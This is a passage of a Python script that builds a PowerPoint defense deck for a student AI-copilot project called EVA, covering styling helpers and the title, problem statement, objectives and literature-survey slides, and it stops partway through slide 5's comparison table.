#!/usr/bin/env python3
"""Build EVA Major I 24-Slide Defense Presentation (16:9 widescreen)."""

import os
from PIL import Image as PILImage
from pptx import Presentation
from pptx.util import Inches, Pt
from pptx.dml.color import RGBColor
from pptx.enum.text import PP_ALIGN, MSO_ANCHOR
from pptx.enum.shapes import MSO_SHAPE
from pptx.oxml.ns import qn
from pptx.oxml import parse_xml

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ASSETS_DIR = os.path.join(BASE_DIR, "assets")
OUT_PPTX = os.path.join(BASE_DIR, "EVA_Major_I_Presentation.pptx")

# Slide dimensions (16:9 Widescreen)
SLIDE_W = 13.333
SLIDE_H = 7.5

# Palette
C_DARK_NAVY = RGBColor(0x0F, 0x17, 0x2A)
C_NAVY = RGBColor(0x1B, 0x36, 0x5D)
C_TEAL = RGBColor(0x0D, 0x94, 0x88)
C_TEAL_DARK = RGBColor(0x0F, 0x76, 0x6E)
C_TEAL_BG = RGBColor(0xF0, 0xFD, 0xFA)
C_TEAL_BORDER = RGBColor(0x5E, 0xEA, 0xD4)
C_CRIMSON = RGBColor(0xDC, 0x26, 0x26)
C_CRIMSON_BG = RGBColor(0xFE, 0xF2, 0xF2)
C_AMBER = RGBColor(0xD9, 0x77, 0x06)
C_AMBER_DARK = RGBColor(0x92, 0x40, 0x0E)
C_AMBER_BG = RGBColor(0xFF, 0xFB, 0xEB)
C_BLUE_BG = RGBColor(0xEF, 0xF6, 0xFF)
C_BLUE_BORDER = RGBColor(0x3B, 0x82, 0xF6)
C_PURPLE = RGBColor(0x7C, 0x3A, 0xED)
C_PURPLE_BG = RGBColor(0xF5, 0xF3, 0xFF)
C_SLATE = RGBColor(0x33, 0x41, 0x55)
C_MUTED = RGBColor(0x64, 0x74, 0x8B)
C_LIGHT_SLATE = RGBColor(0xF8, 0xFA, 0xFC)
C_BORDER = RGBColor(0xCB, 0xD5, 0xE1)
C_LINE = RGBColor(0xE2, 0xE8, 0xF0)
C_WHITE = RGBColor(0xFF, 0xFF, 0xFF)
C_CODE_BG = RGBColor(0x0F, 0x17, 0x2A)
C_CODE_FG = RGBColor(0xE2, 0xE8, 0xF0)
C_CODE_ACCENT = RGBColor(0x5E, 0xEA, 0xD4)

FONT_HEAD = "Calibri"
FONT_BODY = "Calibri"
FONT_CODE = "Consolas"


def asset(name):
    return os.path.join(ASSETS_DIR, name)


def set_bg(slide, color):
    bg = slide.background
    fill = bg.fill
    fill.solid()
    fill.fore_color.rgb = color


def add_rect(slide, x, y, w, h, fill_color=None, line_color=None, line_pt=1.0, rounded=False):
    shape_type = MSO_SHAPE.ROUNDED_RECTANGLE if rounded else MSO_SHAPE.RECTANGLE
    shp = slide.shapes.add_shape(shape_type, Inches(x), Inches(y), Inches(w), Inches(h))
    if rounded and len(shp.adjustments) > 0:
        shp.adjustments[0] = 0.04
    if fill_color is not None:
        shp.fill.solid()
        shp.fill.fore_color.rgb = fill_color
    else:
        shp.fill.background()
    if line_color is not None:
        shp.line.color.rgb = line_color
        shp.line.width = Pt(line_pt)
    else:
        shp.line.fill.background()
    return shp


def add_pill(slide, x, y, w, h, text, fill_color, text_color=C_WHITE,
             line_color=None, font_size=9.0, bold=True):
    shp = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, Inches(x), Inches(y), Inches(w), Inches(h))
    if len(shp.adjustments) > 0:
        shp.adjustments[0] = 0.48
    shp.fill.solid()
    shp.fill.fore_color.rgb = fill_color
    if line_color is not None:
        shp.line.color.rgb = line_color
        shp.line.width = Pt(1.0)
    else:
        shp.line.fill.background()
    tf = shp.text_frame
    tf.word_wrap = False
    tf.margin_left = Inches(0.06)
    tf.margin_right = Inches(0.06)
    tf.margin_top = Inches(0.01)
    tf.margin_bottom = Inches(0.01)
    tf.vertical_anchor = MSO_ANCHOR.MIDDLE
    p = tf.paragraphs[0]
    p.alignment = PP_ALIGN.CENTER
    r = p.add_run()
    r.text = text
    r.font.name = FONT_BODY
    r.font.size = Pt(font_size)
    r.font.bold = bold
    r.font.color.rgb = text_color
    return shp


def add_textbox(slide, x, y, w, h, text="", font_size=12.5, bold=False, italic=False,
                color=C_SLATE, align=PP_ALIGN.LEFT, anchor=MSO_ANCHOR.TOP,
                font_name=FONT_BODY, word_wrap=True, line_spacing=1.12):
    tb = slide.shapes.add_textbox(Inches(x), Inches(y), Inches(w), Inches(h))
    tf = tb.text_frame
    tf.word_wrap = word_wrap
    tf.margin_left = Inches(0.02)
    tf.margin_right = Inches(0.02)
    tf.margin_top = Inches(0.02)
    tf.margin_bottom = Inches(0.02)
    tf.vertical_anchor = anchor
    p = tf.paragraphs[0]
    p.alignment = align
    p.line_spacing = line_spacing
    if text:
        r = p.add_run()
        r.text = text
        r.font.name = font_name
        r.font.size = Pt(font_size)
        r.font.bold = bold
        r.font.italic = italic
        r.font.color.rgb = color
    return tb


def add_bullets(slide, x, y, w, h, items, font_size=12.0, color=C_SLATE,
                bullet_char="▪ ", space_after=4, line_spacing=1.10):
    """items: list of str or (bold_prefix, rest_text) or (bold_prefix, rest_text, prefix_color)."""
    tb = slide.shapes.add_textbox(Inches(x), Inches(y), Inches(w), Inches(h))
    tf = tb.text_frame
    tf.word_wrap = True
    tf.margin_left = Inches(0.03)
    tf.margin_right = Inches(0.03)
    tf.margin_top = Inches(0.02)
    tf.margin_bottom = Inches(0.02)
    for idx, item in enumerate(items):
        p = tf.paragraphs[0] if idx == 0 else tf.add_paragraph()
        p.space_after = Pt(space_after)
        p.line_spacing = line_spacing
        if isinstance(item, tuple):
            prefix = item[0]
            rest = item[1]
            pcol = item[2] if len(item) > 2 else C_NAVY
            r0 = p.add_run()
            r0.text = bullet_char + prefix
            r0.font.name = FONT_BODY
            r0.font.size = Pt(font_size)
            r0.font.bold = True
            r0.font.color.rgb = pcol
            r1 = p.add_run()
            r1.text = rest
            r1.font.name = FONT_BODY
            r1.font.size = Pt(font_size)
            r1.font.color.rgb = color
        else:
            r = p.add_run()
            r.text = bullet_char + item
            r.font.name = FONT_BODY
            r.font.size = Pt(font_size)
            r.font.color.rgb = color
    return tb


def add_card(slide, x, y, w, h, title, fill_color=C_LIGHT_SLATE, border_color=C_BORDER,
             title_color=C_NAVY, header_fill=None, title_size=13.5, rounded=True):
    card = add_rect(slide, x, y, w, h, fill_color=fill_color, line_color=border_color,
                    line_pt=1.1, rounded=rounded)
    if header_fill is not None:
        hdr_h = 0.36
        add_rect(slide, x, y, w, hdr_h, fill_color=header_fill, line_color=None, rounded=False)
        add_textbox(slide, x + 0.12, y + 0.03, w - 0.24, hdr_h - 0.04,
                    title, font_size=title_size, bold=True, color=C_WHITE, anchor=MSO_ANCHOR.MIDDLE)
        return card, y + hdr_h + 0.08
    else:
        add_textbox(slide, x + 0.14, y + 0.09, w - 0.28, 0.30,
                    title, font_size=title_size, bold=True, color=title_color)
        return card, y + 0.42


def add_picture_fit(slide, img_path, x, y, max_w, max_h, border_color=None):
    with PILImage.open(img_path) as im:
        iw, ih = im.size
    aspect = iw / ih
    box_aspect = max_w / max_h
    if aspect >= box_aspect:
        w = max_w
        h = w / aspect
    else:
        h = max_h
        w = h * aspect
    px = x + (max_w - w) / 2.0
    py = y + (max_h - h) / 2.0
    if border_color is not None:
        add_rect(slide, px - 0.03, py - 0.03, w + 0.06, h + 0.06,
                 fill_color=C_WHITE, line_color=border_color, line_pt=1.0, rounded=False)
    pic = slide.shapes.add_picture(img_path, Inches(px), Inches(py), width=Inches(w), height=Inches(h))
    return pic


def set_cell_border(cell, color_hex="CBD5E1", width_emu="12700"):
    tcPr = cell._tc.get_or_add_tcPr()
    for edge in ("lnL", "lnR", "lnT", "lnB"):
        el = tcPr.find(qn(f"a:{edge}"))
        if el is not None:
            tcPr.remove(el)
        ln = parse_xml(
            f'<a:{edge} xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" w="{width_emu}" cap="flat" cmpd="sng" algn="ctr">'
            f'<a:solidFill><a:srgbClr val="{color_hex}"/></a:solidFill>'
            f'</a:{edge}>'
        )
        tcPr.append(ln)


def add_table(slide, x, y, w, h, headers, rows, col_widths=None,
              header_bg=C_NAVY, font_size=9.5, header_size=10.0,
              zebra_bg=C_LIGHT_SLATE, highlight_col=None, highlight_bg=C_TEAL_BG):
    nrows = len(rows) + 1
    ncols = len(headers)
    tbl_shape = slide.shapes.add_table(nrows, ncols, Inches(x), Inches(y), Inches(w), Inches(h))
    tbl = tbl_shape.table
    tbl.first_row = True
    tbl.horz_banding = False

    if col_widths:
        total_w = sum(col_widths)
        for j, cw in enumerate(col_widths):
            tbl.columns[j].width = Inches(w * (cw / total_w))

    # Row heights
    hdr_h = min(0.38, h * 0.16) if nrows > 3 else h * 0.24
    body_h = (h - hdr_h) / max(1, len(rows))
    tbl.rows[0].height = Inches(hdr_h)
    for i in range(1, nrows):
        tbl.rows[i].height = Inches(body_h)

    for j, htxt in enumerate(headers):
        cell = tbl.cell(0, j)
        cell.fill.solid()
        cell.fill.fore_color.rgb = header_bg
        cell.vertical_anchor = MSO_ANCHOR.MIDDLE
        cell.margin_left = Inches(0.06)
        cell.margin_right = Inches(0.06)
        cell.margin_top = Inches(0.03)
        cell.margin_bottom = Inches(0.03)
        set_cell_border(cell, "94A3B8", "12700")
        p = cell.text_frame.paragraphs[0]
        p.alignment = PP_ALIGN.LEFT
        r = p.add_run()
        r.text = htxt
        r.font.name = FONT_BODY
        r.font.size = Pt(header_size)
        r.font.bold = True
        r.font.color.rgb = C_WHITE

    for i, row in enumerate(rows):
        row_bg = C_WHITE if i % 2 == 0 else zebra_bg
        for j, val in enumerate(row):
            cell = tbl.cell(i + 1, j)
            cell.fill.solid()
            if highlight_col is not None and j == highlight_col:
                cell.fill.fore_color.rgb = highlight_bg
            else:
                cell.fill.fore_color.rgb = row_bg
            cell.vertical_anchor = MSO_ANCHOR.MIDDLE
            cell.margin_left = Inches(0.06)
            cell.margin_right = Inches(0.06)
            cell.margin_top = Inches(0.025)
            cell.margin_bottom = Inches(0.025)
            cell.text_frame.word_wrap = True
            set_cell_border(cell, "CBD5E1", "9525")

            txt_color = C_SLATE
            is_bold = (j == 0)
            txt = val
            if isinstance(val, tuple):
                txt, txt_color, is_bold = val[0], val[1], val[2]

            p = cell.text_frame.paragraphs[0]
            p.alignment = PP_ALIGN.LEFT
            p.line_spacing = 1.05
            r = p.add_run()
            r.text = str(txt)
            r.font.name = FONT_BODY
            r.font.size = Pt(font_size)
            r.font.bold = is_bold
            r.font.color.rgb = txt_color
    return tbl_shape


def add_code_box(slide, x, y, w, h, title, code_lines, font_size=9.2):
    add_rect(slide, x, y, w, h, fill_color=C_CODE_BG, line_color=C_NAVY, line_pt=1.0, rounded=True)
    if title:
        add_textbox(slide, x + 0.14, y + 0.06, w - 0.28, 0.24, title,
                    font_size=9.5, bold=True, color=C_CODE_ACCENT, font_name=FONT_CODE)
        cy = y + 0.30
    else:
        cy = y + 0.08
    tb = slide.shapes.add_textbox(Inches(x + 0.14), Inches(cy), Inches(w - 0.28), Inches(h - (cy - y) - 0.06))
    tf = tb.text_frame
    tf.word_wrap = True
    tf.margin_left = Inches(0.01)
    tf.margin_right = Inches(0.01)
    tf.margin_top = Inches(0.01)
    tf.margin_bottom = Inches(0.01)
    for idx, line in enumerate(code_lines):
        p = tf.paragraphs[0] if idx == 0 else tf.add_paragraph()
        p.line_spacing = 1.12
        p.space_after = Pt(1)
        r = p.add_run()
        r.text = line
        r.font.name = FONT_CODE
        r.font.size = Pt(font_size)
        r.font.color.rgb = C_CODE_FG


def add_notes(slide, text):
    notes_slide = slide.notes_slide
    tf = notes_slide.notes_text_frame
    tf.text = text


def add_chrome(slide, slide_num, title, speaker, po_tag, post_mid_badge=None, title_size=21.5):
    set_bg(slide, C_WHITE)
    # Top accent bar
    add_rect(slide, 0.0, 0.0, 9.5, 0.06, fill_color=C_NAVY)
    add_rect(slide, 9.5, 0.0, SLIDE_W - 9.5, 0.06, fill_color=C_TEAL)

    # Top-right pills (right-aligned from x = 12.85)
    cur_right = 12.853
    sp_w = 1.38
    add_pill(slide, cur_right - sp_w, 0.20, sp_w, 0.28, speaker,
             fill_color=C_LIGHT_SLATE, text_color=C_NAVY, line_color=C_NAVY, font_size=8.8)
    cur_right -= (sp_w + 0.08)

    po_w = max(1.15, min(2.35, 0.14 + len(po_tag) * 0.078))
    add_pill(slide, cur_right - po_w, 0.20, po_w, 0.28, po_tag,
             fill_color=C_NAVY, text_color=C_WHITE, font_size=8.3)
    cur_right -= (po_w + 0.08)

    if post_mid_badge:
        pm_w = max(1.65, min(2.35, 0.18 + len(post_mid_badge) * 0.078))
        add_pill(slide, cur_right - pm_w, 0.20, pm_w, 0.28, post_mid_badge,
                 fill_color=C_TEAL, text_color=C_WHITE, font_size=8.2)
        cur_right -= (pm_w + 0.08)

    # Title safely bounded before leftmost pill
    title_w = max(5.2, cur_right - 0.48 - 0.12)
    eff_tsize = min(title_size, 19.0) if len(title) > 50 or title_w < 6.8 else title_size
    add_textbox(slide, 0.48, 0.14, title_w, 0.62, title,
                font_size=eff_tsize, bold=True, color=C_NAVY,
                anchor=MSO_ANCHOR.MIDDLE, font_name=FONT_HEAD, line_spacing=1.05)

    # Header divider
    add_rect(slide, 0.48, 0.80, SLIDE_W - 0.96, 0.015, fill_color=C_LINE)

    # Bottom footer
    add_rect(slide, 0.48, 7.06, SLIDE_W - 0.96, 0.015, fill_color=C_LINE)
    add_textbox(slide, 0.48, 7.11, 8.5, 0.28,
                "EVA: Private AI Operating Layer | Dept. of ECE, JIIT Noida",
                font_size=9.5, color=C_MUTED, anchor=MSO_ANCHOR.MIDDLE)
    add_textbox(slide, 10.6, 7.11, 2.25, 0.28,
                f"Slide {slide_num} / 24",
                font_size=9.5, bold=True, color=C_NAVY, align=PP_ALIGN.RIGHT,
                anchor=MSO_ANCHOR.MIDDLE)


def build_deck():
    prs = Presentation()
    prs.slide_width = Inches(SLIDE_W)
    prs.slide_height = Inches(SLIDE_H)
    blank = prs.slide_layouts[6]

    # =========================================================================
    # SLIDE 1 — TITLE SLIDE [Dark Navy Theme]
    # =========================================================================
    s1 = prs.slides.add_slide(blank)
    set_bg(s1, C_DARK_NAVY)
    add_rect(s1, 0.0, 0.0, SLIDE_W, 0.08, fill_color=C_TEAL)
    add_rect(s1, 0.0, SLIDE_H - 0.08, SLIDE_W, 0.08, fill_color=C_TEAL)

    # Right JIIT Logo Card
    add_rect(s1, 9.75, 1.05, 2.95, 3.45, fill_color=C_WHITE, line_color=C_TEAL, line_pt=2.0, rounded=True)
    add_picture_fit(s1, asset("jiit_logo.png"), 9.90, 1.15, 2.65, 2.75)
    add_textbox(s1, 9.85, 3.95, 2.75, 0.48,
                "Jaypee Institute of Information\nTechnology, Noida (U.P.)",
                font_size=9.8, bold=True, color=C_NAVY, align=PP_ALIGN.CENTER)

    # Top badge
    add_pill(s1, 0.65, 0.72, 4.15, 0.34,
             "B.TECH MAJOR I PROJECT DEFENSE · NOV 2026",
             fill_color=C_TEAL, text_color=C_WHITE, font_size=10.0)

    # Main Title & Subtitle
    add_textbox(s1, 0.65, 1.25, 8.75, 1.55,
                "EVA: PRIVATE AI OPERATING LAYER AND AUTONOMOUS DEVELOPER COPILOT",
                font_size=30.0, bold=True, color=C_WHITE, font_name=FONT_HEAD, line_spacing=1.10)
    add_textbox(s1, 0.65, 2.88, 8.75, 0.90,
                "Deterministic, AST-Aware Multi-Agent Desktop Runtime with RFC 6455 Biometric Gateway & Local Quantized Inference",
                font_size=15.0, color=RGBColor(0xCB, 0xD5, 0xE1), line_spacing=1.18)

    # Team & Guidance Card
    add_rect(s1, 0.65, 3.98, 8.75, 1.75, fill_color=RGBColor(0x16, 0x24, 0x3D),
             line_color=RGBColor(0x33, 0x41, 0x55), line_pt=1.0, rounded=True)
    add_textbox(s1, 0.85, 4.10, 8.35, 0.32,
                "Dept. of Electronics & Communication Engineering  |  JIIT Noida",
                font_size=12.0, bold=True, color=C_CODE_ACCENT)
    add_textbox(s1, 0.85, 4.46, 8.35, 0.34,
                "Team:  Aman Raj (9923102023)  ·  Aman Verma (9923102024)  ·  Shivam Kashyap (9923102038)",
                font_size=12.0, bold=True, color=C_WHITE)
    add_textbox(s1, 0.85, 4.86, 8.35, 0.34,
                "Supervisor: Dr. Abhishek Kashyap (Assistant Professor, ECE)    |    HOD: Prof. Dr. Arti Noor",
                font_size=11.5, color=RGBColor(0xCB, 0xD5, 0xE1))
    add_textbox(s1, 0.85, 5.26, 8.35, 0.34,
                "Repo: github.com/AmanVerma1067/EVA  |  Node v22.21.1 · TS 5.5 · Vitest 2.0 · Ollama",
                font_size=9.8, color=RGBColor(0x94, 0xA3, 0xB8), font_name=FONT_CODE)

    # Bottom 4 KPI Pills
    kpis_s1 = [
        ("36 Registered Tools", "28 Baseline + 8 Post-Mid-Viva"),
        ("44 / 44 Test Suites", "267 / 267 Passing (100%)"),
        ("81 / 100 Benchmark", "100% Intent F1 · -96.3% AST"),
        ("0.0% Security FNR", "4-Tier Policy + RFC 6455 Bio"),
    ]
    for idx, (k1, k2) in enumerate(kpis_s1):
        kx = 0.65 + idx * 3.05
        add_rect(s1, kx, 6.02, 2.88, 0.96, fill_color=RGBColor(0x1E, 0x29, 0x3B),
                 line_color=C_TEAL, line_pt=1.2, rounded=True)
        add_textbox(s1, kx + 0.12, 6.10, 2.64, 0.36, k1,
                    font_size=13.5, bold=True, color=C_CODE_ACCENT, align=PP_ALIGN.CENTER)
        add_textbox(s1, kx + 0.12, 6.50, 2.64, 0.34, k2,
                    font_size=10.0, color=C_WHITE, align=PP_ALIGN.CENTER)

    add_notes(s1, (
        "Good morning respected panel, Dr. Abhishek Kashyap, and Prof. Arti Noor. I am Aman Verma, Lead Systems "
        "Architect, presenting EVA alongside Aman Raj and Shivam Kashyap. Since our mid-term review, we expanded EVA "
        "across Phases 18 to 22 into a 36-tool, 267-test deterministic AI operating layer with AST slicing, self-healing "
        "refactors, biometric mobile approval, and offline local inference."
    ))

    # =========================================================================
    # SLIDE 2 — PROBLEM STATEMENT, PRINCIPLES & POST-MID-VIVA PROGRESS DELTA
    # =========================================================================
    s2 = prs.slides.add_slide(blank)
    add_chrome(s2, 2, "Problem Statement, Design Principles & Post-Mid-Viva Delta",
               "Aman Verma", "PO1 · PO2 · PO6")

    # Left column (48%): 5 Bottlenecks + 5 Principles
    _, cy = add_card(s2, 0.48, 0.95, 5.95, 3.05,
                     "Five Systemic Bottlenecks in Cloud AI Agents",
                     fill_color=C_CRIMSON_BG, border_color=C_CRIMSON,
                     header_fill=C_CRIMSON, title_size=12.5)
    add_bullets(s2, 0.62, cy, 5.68, 2.55, [
        ("1. Context Tax & Bloat: ", "Raw file dumps inflate API bills ($3–$15/MTok) and hit quotas.", C_CRIMSON),
        ("2. Generative Over-Engineering: ", "Speculative classes & redundant npm deps violate YAGNI.", C_CRIMSON),
        ("3. Silent Regressions: ", "Unverified file edits break existing unit tests with no rollback.", C_CRIMSON),
        ("4. 'LLM as Security Boundary': ", "Prompt-injection payloads hijack ambient shell privileges.", C_CRIMSON),
        ("5. Cloud / Air-Gap Failure: ", "Continuous cloud reliance leaks IP and fails offline.", C_CRIMSON),
    ], font_size=10.8, space_after=4)

    _, cy2 = add_card(s2, 0.48, 4.15, 5.95, 2.78,
                      "EVA's Five Inviolable Architectural Principles",
                      fill_color=C_BLUE_BG, border_color=C_NAVY,
                      header_fill=C_NAVY, title_size=12.5)
    add_bullets(s2, 0.62, cy2, 5.68, 2.28, [
        ("P1 · LLM Never Security Boundary: ", "Deterministic PolicyEngine arbitrates every tool call."),
        ("P2 · Verify Before Success: ", "Strict ACTION -> RESULT -> VERIFICATION lifecycle."),
        ("P3 · Fail Closed: ", "Ambiguous permissions or Zod mismatches trigger immediate DENY."),
        ("P4 · Minimal Token Overhead: ", "TypeScript AST symbol slicing strips boilerplate."),
        ("P5 · Biometric Governance: ", "Out-of-band mobile FaceID/TouchID for SENSITIVE ops."),
    ], font_size=10.6, space_after=3)

    # Right column (52%): Highlighted Delta Card
    add_card(s2, 6.62, 0.95, 6.23, 5.98,
             "Mid-Term Baseline vs. Post-Mid-Viva Expansion (Phases 18–22)",
             fill_color=C_TEAL_BG, border_color=C_TEAL,
             header_fill=C_TEAL, title_size=13.0)

    add_table(s2, 6.78, 1.46, 5.91, 2.30,
              headers=["Metric / Capability", "Mid-Term (Ph 0–17)", "Final Viva (Ph 18–22)"],
              rows=[
                  ["Registered Tools", "28 Baseline Tools", ("36 Tools (+8 New)", C_TEAL_DARK, True)],
                  ["Vitest Test Suites", "38 Suites (206 Tests)", ("44 Suites / 267 Tests (+61)", C_TEAL_DARK, True)],
                  ["Context Optimization", "Heuristic prompt cache", ("AST Slicer (-76% to -96% tok)", C_TEAL_DARK, True)],
                  ["Code Governance", "Static schema checks", ("Ponytail 7-Step YAGNI + Audit", C_TEAL_DARK, True)],
                  ["Refactor Safety", "Single-step file write", ("Self-Healing + Vitest Rollback", C_TEAL_DARK, True)],
                  ["Mobile & Inference", "CLI pairing stubs / Cloud", ("RFC 6455 Bio + Ollama Offline", C_TEAL_DARK, True)],
              ],
              col_widths=[1.8, 1.8, 2.3], header_bg=C_NAVY, font_size=9.5, header_size=9.8,
              highlight_col=2, highlight_bg=C_WHITE)

    add_textbox(s2, 6.78, 3.88, 5.91, 0.28,
                "5 Major Post-Mid-Viva Subsystems Delivered (~60% of Defense Depth):",
                font_size=11.0, bold=True, color=C_NAVY)

    subsystems_s2 = [
        ("Phase 18 · Aware Context Engine: ", "ts.createSourceFile() slicing + TokenBudgetRadar."),
        ("Phase 19 · Ponytail YAGNI System: ", "7-step ladder (4 modes) + 100-pt CodeReviewAuditor."),
        ("Phase 20 · Self-Healing Refactor: ", "Atomic multi-file DiffEngine + automatic Vitest rollback."),
        ("Phase 21 · RFC 6455 Companion: ", "Zero-dep WS (:8765) + HMAC-SHA256 FaceID signoff."),
        ("Phase 22 · Ollama & Benchmarks: ", "DeepSeek-R1/Llama 3 local stream + 81/100 capstone score."),
    ]
    add_bullets(s2, 6.80, 4.18, 5.88, 2.65, subsystems_s2,
                font_size=10.6, space_after=5, pcol=C_TEAL_DARK) if False else None
    # Note: add_bullets uses tuple[2] for prefix color
    add_bullets(s2, 6.80, 4.18, 5.88, 2.65,
                [(a, b, C_TEAL_DARK) for a, b in subsystems_s2],
                font_size=10.6, space_after=5)

    add_notes(s2, (
        "Commercial AI copilots suffer from five systemic failures: high token bloat, speculative over-engineering, "
        "silent test regressions, unsafe LLM-based guardrails, and cloud lock-in. At our mid-term evaluation, EVA stood "
        "at Phases 0–17 with 28 tools and 38 test suites. Post-midterm, we delivered five major subsystems across "
        "Phases 18–22, reaching 36 tools, 44 suites, 267 passing tests, and an 81/100 benchmark score."
    ))

    # =========================================================================
    # SLIDE 3 — MEASURABLE OBJECTIVES (O1–O5), WBS & ROADMAP
    # =========================================================================
    s3 = prs.slides.add_slide(blank)
    add_chrome(s3, 3, "Measurable Objectives (O1–O5), WBS & Project Roadmap",
               "Aman Verma", "PO1 · PO2 · PO10 · PO11")

    objs = [
        ("O1 · Intent Precision", ">= 98% Acc, F1 >= 0.98\nLatency < 0.1 ms (15 queries)", C_NAVY),
        ("O2 · Token Reduction", "25–95% AST / Compaction\n>= $35 saved / 100K calls", C_TEAL),
        ("O3 · Security Policy", "100% Policy Adherence\n0.0% False Negative Rate", C_CRIMSON),
        ("O4 · Zero-Regression", "100% Disk Rollback on\nAudit or Vitest Failure", C_AMBER),
        ("O5 · Pipeline Latency", "Median Local P50 <= 2.0 ms\nEnd-to-End w/ Local TTFT", C_NAVY),
    ]
    for i, (ot, ob, oc) in enumerate(objs):
        ox = 0.48 + i * 2.50
        add_rect(s3, ox, 0.92, 2.38, 1.06, fill_color=C_LIGHT_SLATE, line_color=oc, line_pt=1.3, rounded=True)
        add_rect(s3, ox, 0.92, 2.38, 0.30, fill_color=oc, rounded=False)
        add_textbox(s3, ox + 0.06, 0.93, 2.26, 0.28, ot, font_size=10.5, bold=True,
                    color=C_WHITE, align=PP_ALIGN.CENTER, anchor=MSO_ANCHOR.MIDDLE)
        add_textbox(s3, ox + 0.06, 1.26, 2.26, 0.68, ob, font_size=9.8, bold=True,
                    color=C_SLATE, align=PP_ALIGN.CENTER, anchor=MSO_ANCHOR.MIDDLE)

    # Middle: Figure 1.1 (WBS Phases 0-22)
    add_picture_fit(s3, asset("fig_1_1.png"), 0.48, 2.08, 12.37, 3.68, border_color=C_BORDER)

    # Bottom: Concise Table 1.1 timeline strip
    add_table(s3, 0.48, 5.84, 12.37, 1.12,
              headers=["Wks 1–3 (Ph 0–2)", "Wks 4–6 (Ph 3–5)", "Wks 7–12 (Ph 6–12)",
                       "Wks 13–16 (Ph 13–17)", "Wks 17–25 (Ph 18–20) *", "Wks 26–33 (Ph 21–22) *"],
              rows=[[
                  "PRD, STRIDE, Zod,\nPolicyEngine, 28 tools",
                  "HMAC pairing, Clang\nPTT, Desktop TCC",
                  "Claude headless, ReAct\nAgentBrain, Vision OCR",
                  "12 Gates, EvaDoctor,\nSBOM & Mid-Term",
                  ("AST Slicer, Token Radar,\nYAGNI, Self-Healing", C_TEAL_DARK, True),
                  ("RFC 6455 Gateway, Ollama\nStreaming, 44 Suites", C_TEAL_DARK, True),
              ]],
              header_bg=C_NAVY, font_size=8.6, header_size=8.8)

    add_notes(s3, (
        "We formalized five quantitative engineering objectives O1 through O5 covering sub-0.1 ms intent F1 above 0.98, "
        "up to 95 percent AST token reduction, zero false negatives on adversarial vectors, 100 percent Vitest rollback, "
        "and sub-2 millisecond local pipeline latency. Figure 1.1 maps our 23-phase WBS across 33 weeks, highlighting "
        "Milestone 4 as our post-midterm expansion."
    ))

    # =========================================================================
    # SLIDE 4 — LITERATURE SURVEY I: CRITICAL REVIEW OF EXISTING PARADIGMS
    # =========================================================================
    s4 = prs.slides.add_slide(blank)
    add_chrome(s4, 4, "Literature Survey I: Critical Review of Existing Paradigms",
               "Aman Verma", "PO2 · PO12")

    add_textbox(s4, 0.48, 0.90, 12.37, 0.30,
                "Analytical synthesis of contemporary AI developer paradigms and foundational IEEE/ICLR literature ([1]–[12]):",
                font_size=11.5, bold=True, color=C_MUTED)

    lit_rows = [
        [("1. Cloud IDE Autocomplete Copilots\n(GitHub Copilot, Tabnine) [5]", C_NAVY, True),
         "Inline next-token prediction via IDE Language Server Protocol (LSP) hooks.",
         "Stateless buffer context; zero OS/terminal visibility; continuous outbound telemetry leaks proprietary code."],
        [("2. Unbounded Autonomous CLI Agents\n(AutoGPT, Claude Code CLI) [4]", C_NAVY, True),
         "Iterative ReAct reasoning loops (Yao et al., ICLR 2023) chaining terminal commands.",
         "Risk runaway retry loops, ambient-privilege shell execution, and prompt saturation from raw stdout dumps."],
        [("3. Classical Vector RAG Code Engines\n(LlamaIndex, LangChain) [6], [8]", C_NAVY, True),
         "Dense embedding retrieval over fixed token-window text chunks.",
         "Arbitrary line chunking fractures class boundaries and severs type signatures, degrading refactor accuracy."],
        [("4. Ungated Tool-Calling Frameworks\n(Prompt-Guarded Agents) [7], [9]", C_NAVY, True),
         "System-prompt instructions ('do not run dangerous commands') for safety.",
         "Repeatedly bypassed by direct and indirect prompt injection in READMEs/webpages (Morales et al., IEEE S&P 2024)."],
        [("5. Quantized Local Runtimes\n(llama.cpp, Ollama) [10], [12]", C_NAVY, True),
         "Local 4-bit GGUF inference (Q4_K_M; Kim et al., IEEE Micro 2024) on consumer GPUs.",
         "Provide raw token generation only—no tool orchestration, AST slicing, policy sandboxing, or mobile signoff."],
    ]
    add_table(s4, 0.48, 1.24, 12.37, 5.15,
              headers=["Paradigm & Literature Basis", "Core Mechanism", "Structural Limitations & Failure Modes"],
              rows=lit_rows, col_widths=[3.4, 3.8, 5.1],
              header_bg=C_NAVY, font_size=10.5, header_size=11.0)

    add_rect(s4, 0.48, 6.48, 12.37, 0.46, fill_color=C_TEAL_BG, line_color=C_TEAL, line_pt=1.2, rounded=True)
    add_textbox(s4, 0.62, 6.53, 12.10, 0.36,
                "Key Takeaway: Prior work either prioritizes cloud intelligence without deterministic safety/cost controls, or local execution without orchestration.",
                font_size=11.0, bold=True, color=C_TEAL_DARK, anchor=MSO_ANCHOR.MIDDLE)

    add_notes(s4, (
        "Chapter 2 evaluates five contemporary paradigms across 2023–2025 literature. Cloud copilots lack OS control and "
        "leak source telemetry. ReAct CLI agents run unbounded loops without rollback. Fixed-window RAG fractures AST "
        "structures. Prompt-guarded tool callers fail under indirect injection, as shown in IEEE S&P 2024. Finally, local "
        "GGUF runtimes lack deterministic orchestration and security."
    ))

    # =========================================================================
    # SLIDE 5 — LITERATURE SURVEY II: COMPARATIVE MATRIX & RESEARCH GAPS
    # =========================================================================
    s5 = prs.slides.add_slide(blank)
    add_chrome(s5, 5, "Literature Survey II: Comparative Matrix & Research Gaps",
               "Aman Verma", "PO2 · PO11 · PO12")

    comp_rows = [
        ["Methodology", "Inline next-token prediction", "Unbounded cloud ReAct loop", "Dense vector chunk search", ("Deterministic Multi-Tier OS Layer", C_TEAL_DARK, True)],
        ["Context Slicing", "Open editor buffer window", "Full raw file ingestion", "Fixed token-window chunks", ("AST Symbol Parser (-80% to -96%)", C_TEAL_DARK, True)],
        ["Offline Mode", "0% (Cloud required)", "0% (Cloud API required)", "Partial (Local vector DB)", ("100% Offline (Ollama GGUF)", C_TEAL_DARK, True)],
        ["Security Model", "Cloud autocomplete sandbox", "Unrestricted shell access", "Read-only retrieval", ("4-Tier Policy + 12 Gates + Biometrics", C_TEAL_DARK, True)],
        ["Self-Healing", "None", "Unverified retries", "None", ("Atomic Diff + Snapshot + Vitest Rollback", C_TEAL_DARK, True)],
